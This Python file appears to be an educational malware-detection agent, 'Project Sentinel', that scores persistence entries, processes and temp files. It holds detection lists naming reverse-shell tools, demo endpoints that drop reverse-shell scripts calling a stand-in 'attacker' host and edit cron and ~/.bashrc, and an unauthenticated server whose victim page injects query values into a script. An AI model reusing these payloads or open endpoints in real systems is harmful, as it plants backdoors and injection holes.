#!/usr/bin/env python3
# sentinel_agent.py
# ══════════════════════════════════════════════════════════
# Project Sentinel — Remote Agent
# Run this on ANY machine (Windows/Linux/Kali) to make it
# discoverable and scannable by the main Sentinel dashboard.
#
# Usage:
#   python sentinel_agent.py
#   python sentinel_agent.py --port 5001
#   python sentinel_agent.py --host 0.0.0.0 --port 5001
#
# The main Sentinel dashboard will auto-discover this machine.
# ══════════════════════════════════════════════════════════

import os
import sys
import json
import socket
import platform
import subprocess
import argparse
import hashlib
import time
from datetime import datetime

try:
    from flask import Flask, jsonify, request
except ImportError:
    print("Flask not installed. Run: pip install flask")
    sys.exit(1)

try:
    import psutil
    HAS_PSUTIL = True
except ImportError:
    HAS_PSUTIL = False
    print("[Agent] psutil not found — process scanning disabled")

app = Flask(__name__)
START_TIME = time.time()

# ── OS Detection ──────────────────────────────────────────────
IS_WINDOWS = sys.platform == "win32"
IS_LINUX   = sys.platform.startswith("linux")

# ── Malware signatures ────────────────────────────────────────
MALWARE_SIGS = [
    b"VirtualAllocEx", b"CreateRemoteThread", b"WriteProcessMemory",
    b"SetWindowsHookEx", b"GetAsyncKeyState", b"keylogger",
    b"reverse_shell", b"shellcode", b"msfvenom", b"metasploit",
    b"powershell -enc", b"DownloadString", b"CryptEncrypt",
    b"ransom", b"bitcoin", b"invoke-expression",
]

RISK_LOCATIONS = {
    "temp": 6, "tmp": 6, "downloads": 4,
    "appdata": 3, "desktop": 3, "home": 2,
}

SUSPICIOUS_EXTS = {
    ".sh": 4, ".py": 2, ".bash": 3,
    ".bat": 5, ".ps1": 5, ".vbs": 5,
    ".exe": 3, ".elf": 4,
}

# ── Risk scoring ──────────────────────────────────────────────

def score_file(path):
    score   = 0
    reasons = []
    path_l  = path.lower()

    for loc, pts in RISK_LOCATIONS.items():
        if loc in path_l:
            score += pts
            reasons.append(f"Location: {loc} folder")
            break

    ext = os.path.splitext(path)[1].lower()
    if ext in SUSPICIOUS_EXTS:
        score += SUSPICIOUS_EXTS[ext]
        reasons.append(f"Suspicious extension: {ext}")

    return score, reasons


def scan_content(path):
    try:
        with open(path, "rb") as f:
            content = f.read(65536)
        matches = [s.decode() for s in MALWARE_SIGS if s in content]
        return bool(matches), matches
    except Exception:
        return False, []


def risk_level(score):
    if score >= 7: return "High"
    if score >= 4: return "Medium"
    return "Low"


# ── Linux persistence locations ───────────────────────────────
LINUX_PERSISTENCE = [
    ("/etc/cron.d",          "Cron Job"),
    ("/etc/cron.daily",      "Cron Daily"),
    ("/etc/cron.hourly",     "Cron Hourly"),
    ("/etc/init.d",          "Init Script"),
    ("/etc/rc.local",        "RC Local"),
    ("/etc/systemd/system",  "Systemd Service"),
    (os.path.expanduser("~/.bashrc"),     "Bashrc"),
    (os.path.expanduser("~/.bash_profile"),"Bash Profile"),
    (os.path.expanduser("~/.profile"),    "Profile"),
    (os.path.expanduser("~/.config/autostart"), "Autostart"),
]


def scan_linux_persistence():
    entries = []
    for loc, label in LINUX_PERSISTENCE:
        if not os.path.exists(loc):
            continue
        if os.path.isfile(loc):
            try:
                score, reasons = score_file(loc)
                is_mal, matches = scan_content(loc)
                if is_mal: score += 4; reasons.insert(0, "Malicious content")
                entries.append({
                    "name":       os.path.basename(loc),
                    "path":       loc,
                    "location":   label,
                    "risk_score": score,
                    "risk_level": risk_level(score),
                    "is_malicious": is_mal,
                    "mal_matches": matches[:3],
                    "reasons":    reasons[:3],
                })
            except Exception:
                pass
        elif os.path.isdir(loc):
            try:
                for fname in os.listdir(loc):
                    fpath = os.path.join(loc, fname)
                    if not os.path.isfile(fpath): continue
                    score, reasons = score_file(fpath)
                    is_mal, matches = scan_content(fpath)
                    if is_mal: score += 4; reasons.insert(0, "Malicious content")
                    entries.append({
                        "name":       fname,
                        "path":       fpath,
                        "location":   label,
                        "risk_score": score,
                        "risk_level": risk_level(score),
                        "is_malicious": is_mal,
                        "mal_matches": matches[:3],
                        "reasons":    reasons[:3],
                    })
            except Exception:
                pass
    return entries


def scan_windows_persistence():
    entries = []
    try:
        import winreg
        for hive, hive_name in [
            (winreg.HKEY_CURRENT_USER,  "HKCU Run"),
            (winreg.HKEY_LOCAL_MACHINE, "HKLM Run"),
        ]:
            try:
                key = winreg.OpenKey(hive,
                    r"Software\Microsoft\Windows\CurrentVersion\Run")
                i = 0
                while True:
                    try:
                        name, val, _ = winreg.EnumValue(key, i)
                        score, reasons = score_file(val)
                        is_mal, matches = scan_content(val)
                        if is_mal: score += 4
                        entries.append({
                            "name": name, "path": val,
                            "location": hive_name,
                            "risk_score": score,
                            "risk_level": risk_level(score),
                            "is_malicious": is_mal,
                            "mal_matches": matches[:3],
                            "reasons": reasons[:3],
                        })
                        i += 1
                    except OSError:
                        break
            except Exception:
                pass
    except ImportError:
        pass
    return entries


# ── Process scan ──────────────────────────────────────────────

def scan_processes():
    if not HAS_PSUTIL:
        return []
    procs = []
    for p in psutil.process_iter(['pid','name','exe','cpu_percent']):
        try:
            info = p.info
            path = info.get('exe') or ''
            score, reasons = score_file(path) if path else (0, [])
            procs.append({
                "pid":        info['pid'],
                "name":       info['name'] or '?',
                "path":       path,
                "cpu":        info.get('cpu_percent', 0),
                "risk_score": score,
                "risk_level": risk_level(score),
                "reasons":    reasons[:2],
            })
        except Exception:
            pass
    return sorted(procs, key=lambda x: -x['risk_score'])[:50]


# ── API Routes ────────────────────────────────────────────────

@app.route('/ping')
def ping():
    """Discovery endpoint — returns machine info."""
    return jsonify({
        "hostname": socket.gethostname(),
        "os":       platform.system() + " " + platform.release(),
        "platform": platform.system().lower(),
        "version":  platform.version()[:40],
        "uptime":   int(time.time() - START_TIME),
        "agent":    "sentinel_agent/1.0",
        "ip":       get_local_ip(),
    })


@app.route('/scan')
def scan():
    """Full scan results — persistence + processes."""
    if IS_WINDOWS:
        entries = scan_windows_persistence()
    else:
        entries = scan_linux_persistence()

    processes = scan_processes()
    high   = len([e for e in entries if e['risk_level']=='High'])
    medium = len([e for e in entries if e['risk_level']=='Medium'])
    low    = len([e for e in entries if e['risk_level']=='Low'])

    return jsonify({
        "hostname":   socket.gethostname(),
        "os":         platform.system() + " " + platform.release(),
        "platform":   platform.system().lower(),
        "scanned_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "summary": {
            "total": len(entries),
            "high":  high,
            "medium":medium,
            "low":   low,
        },
        "entries":   entries,
        "processes": processes[:20],
    })


@app.route('/status')
def status():
    return jsonify({
        "status":   "running",
        "hostname": socket.gethostname(),
        "os":       platform.system(),
        "uptime":   int(time.time() - START_TIME),
    })


# ── Remote Processes ──────────────────────────────────────────
@app.route('/processes')
def remote_processes():
    """Return running processes with risk scoring."""
    try:
        import psutil
        procs = []
        SUSPICIOUS = ['nc','netcat','ncat','socat','msfconsole','msfvenom',
                      'python -c','bash -i','sh -i','perl -e','ruby -e',
                      'wget','curl','chmod 777','base64 -d']
        for p in psutil.process_iter(['pid','name','exe','cmdline','cpu_percent']):
            try:
                info  = p.info
                name  = info.get('name') or ''
                exe   = info.get('exe')  or ''
                cmd   = ' '.join(info.get('cmdline') or [])
                score = 0
                reasons = []
                for s in SUSPICIOUS:
                    if s in cmd.lower() or s in name.lower():
                        score += 8
                        reasons.append(f"Suspicious keyword: {s}")
                if exe and not exe.startswith(('/usr','/bin','/sbin','/lib','/opt')):
                    score += 3
                    reasons.append("Unusual executable path")
                level = 'High' if score >= 8 else 'Medium' if score >= 3 else 'Low'
                procs.append({
                    'pid': info['pid'], 'name': name, 'path': exe,
                    'cpu': info.get('cpu_percent', 0) or 0,
                    'risk_score': score, 'risk_level': level, 'reasons': reasons,
                })
            except Exception:
                pass
        procs.sort(key=lambda x: -x['risk_score'])
        return jsonify(procs)
    except Exception as e:
        return jsonify({"error": str(e)})


# ── Remote Files ──────────────────────────────────────────────
@app.route('/files')
def remote_files():
    """Scan suspicious dirs for malicious files."""
    import os, hashlib
    WATCH_DIRS = ['/tmp', '/var/tmp', os.path.expanduser('~')]
    DANGEROUS_EXTS = {'.sh','.py','.pl','.rb','.php','.elf','.out'}
    SIGNATURES = [
        b'/bin/bash -i', b'nc -e', b'ncat -e', b'python -c',
        b'base64 -d', b'chmod 777', b'wget http', b'curl http',
        b'msfvenom', b'/dev/tcp',
    ]
    results = []
    for d in WATCH_DIRS:
        if not os.path.exists(d):
            continue
        try:
            for fname in os.listdir(d):
                fpath = os.path.join(d, fname)
                if not os.path.isfile(fpath):
                    continue
                ext   = os.path.splitext(fname)[1].lower()
                score = 0
                reasons = []
                matches = []
                if ext in DANGEROUS_EXTS:
                    score += 5
                    reasons.append(f"Dangerous extension: {ext}")
                try:
                    with open(fpath, 'rb') as f:
                        content = f.read(4096)
                    for sig in SIGNATURES:
                        if sig in content:
                            score += 8
                            matches.append(sig.decode('utf-8', errors='replace'))
                            reasons.append(f"Signature: {sig[:30].decode('utf-8',errors='replace')}")
                except Exception:
                    pass
                if score > 0:
                    level = 'High' if score >= 8 else 'Medium' if score >= 4 else 'Low'
                    results.append({
                        'name': fname, 'path': fpath, 'status': 'Found',
                        'process': '—', 'risk_score': score, 'risk_level': level,
                        'is_malicious': score >= 8, 'mal_matches': matches,
                        'reasons': reasons,
                    })
        except Exception:
            pass
    return jsonify(results)


# ── Remote Simulate ───────────────────────────────────────────
@app.route('/simulate/<action>', methods=['POST'])
def remote_simulate(action):
    """Run simulation actions on this Linux machine."""
    import subprocess
    results = {"action": action, "success": False, "message": ""}

    try:
        if action == "cron_add":
            # Add fake malicious cron job
            cron_line = "* * * * * root echo 'SentinelTest_virus' > /tmp/.sentinel_test"
            with open('/tmp/sentinel_cron_test', 'w') as f:
                f.write(cron_line + "\n")
            subprocess.run(['sudo','cp','/tmp/sentinel_cron_test',
                            '/etc/cron.d/sentinel_test'], capture_output=True)
            results = {"success": True, "message": "Fake cron job injected → /etc/cron.d/sentinel_test"}

        elif action == "cron_remove":
            subprocess.run(['sudo','rm','-f','/etc/cron.d/sentinel_test'], capture_output=True)
            import os; os.remove('/tmp/sentinel_cron_test') if os.path.exists('/tmp/sentinel_cron_test') else None
            results = {"success": True, "message": "Fake cron job removed"}

        elif action == "bashrc_add":
            with open(os.path.expanduser('~/.bashrc'), 'a') as f:
                f.write("\n# SentinelTest_virus — persistence test\nexport SENTINEL_TEST=1\n")
            results = {"success": True, "message": "Fake entry added to ~/.bashrc"}

        elif action == "bashrc_remove":
            brc = os.path.expanduser('~/.bashrc')
            with open(brc, 'r') as f:
                lines = f.readlines()
            with open(brc, 'w') as f:
                f.writelines(l for l in lines if 'SentinelTest' not in l and 'SENTINEL_TEST' not in l)
            results = {"success": True, "message": "Fake entry removed from ~/.bashrc"}

        elif action == "drop_file":
            with open('/tmp/INFECTED_DO_NOT_OPEN.sh', 'w') as f:
                f.write("#!/bin/bash\n# SentinelTest virus\nnc -e /bin/bash 0.0.0.0 4444\n")
            results = {"success": True, "message": "Fake malware file dropped → /tmp/INFECTED_DO_NOT_OPEN.sh"}

        elif action == "remove_file":
            import os
            fp = '/tmp/INFECTED_DO_NOT_OPEN.sh'
            if os.path.exists(fp):
                os.remove(fp)
            results = {"success": True, "message": "Fake malware file removed"}

        elif action == "reverse_shell":
            import os
            rs_path = '/tmp/.r3v3rse_shell.sh'
            with open(rs_path, 'w') as f:
                f.write("#!/bin/bash\n# SentinelTest reverse shell backdoor\n"
                        "# Educational demo — does NOT connect anywhere\n"
                        "bash -i >& /dev/tcp/attacker/4444 0>&1\n")
            os.chmod(rs_path, 0o755)
            results = {"success": True, "message": f"Reverse shell backdoor planted → {rs_path}"}

        elif action == "reverse_shell_remove":
            import os
            fp = '/tmp/.r3v3rse_shell.sh'
            if os.path.exists(fp):
                os.remove(fp)
            results = {"success": True, "message": "Reverse shell removed"}

        else:
            results = {"success": False, "message": f"Unknown action: {action}"}

    except Exception as e:
        results = {"success": False, "message": str(e)}

    return jsonify(results)


# ── Victim page ───────────────────────────────────────────────
@app.route('/victim_view')
def victim_view():
    attack  = request.args.get('attack', 'malware_attack')
    os_type = request.args.get('os', 'linux')
    import os as _os
    tmpl = _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), 'templates', 'victim.html')
    with open(tmpl, 'r') as f:
        html = f.read()
    inject = f"""<script>
    const _p=new URLSearchParams();
    _p.set('attack','{attack}');
    _p.set('os','{os_type}');
    window.history.replaceState(null,'','?'+_p.toString());
    </script>"""
    html = html.replace('</head>', inject+'</head>')
    return html


@app.route('/attack_demo', methods=['POST'])
def attack_demo():
    import subprocess, threading, os as _os
    data   = request.json or {}
    action = data.get('action', 'malware_attack')
    port   = 5001
    url    = f"http://127.0.0.1:{port}/victim_view?attack={action}&os={'windows' if platform.system()=='Windows' else 'linux'}"
    def open_browser():
        time.sleep(0.5)
        try:
            if platform.system() == 'Linux':
                subprocess.Popen(['xdg-open', url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                try:
                    subprocess.Popen(['notify-send','-u','critical','-t','8000',
                                      '⚠ SENTINEL ATTACK', f'Attack: {action.upper()}'],
                                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                except Exception: pass
            elif platform.system() == 'Windows':
                subprocess.Popen(['cmd','/c','start',url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception as e:
            print(f"[Agent] Browser open failed: {e}")
    threading.Thread(target=open_browser, daemon=True).start()
    return jsonify({"success": True, "url": url, "message": f"Victim screen opening on {platform.node()}"})


def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


# ── Run ───────────────────────────────────────────────────────
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Project Sentinel Agent")
    parser.add_argument("--host", default="0.0.0.0",  help="Host to bind")
    parser.add_argument("--port", default=5001, type=int, help="Port to bind")
    args = parser.parse_args()

    local_ip = get_local_ip()
    print(f"""
╔══════════════════════════════════════════════╗
║     PROJECT SENTINEL — REMOTE AGENT          ║
╠══════════════════════════════════════════════╣
║  Hostname : {socket.gethostname():<32} ║
║  OS       : {(platform.system()+' '+platform.release()):<32} ║
║  IP       : {local_ip:<32} ║
║  Port     : {args.port:<32} ║
╠══════════════════════════════════════════════╣
║  Main dashboard will auto-discover this      ║
║  machine on the same network.                ║
╚══════════════════════════════════════════════╝
""")
    app.run(host=args.host, port=args.port, debug=False)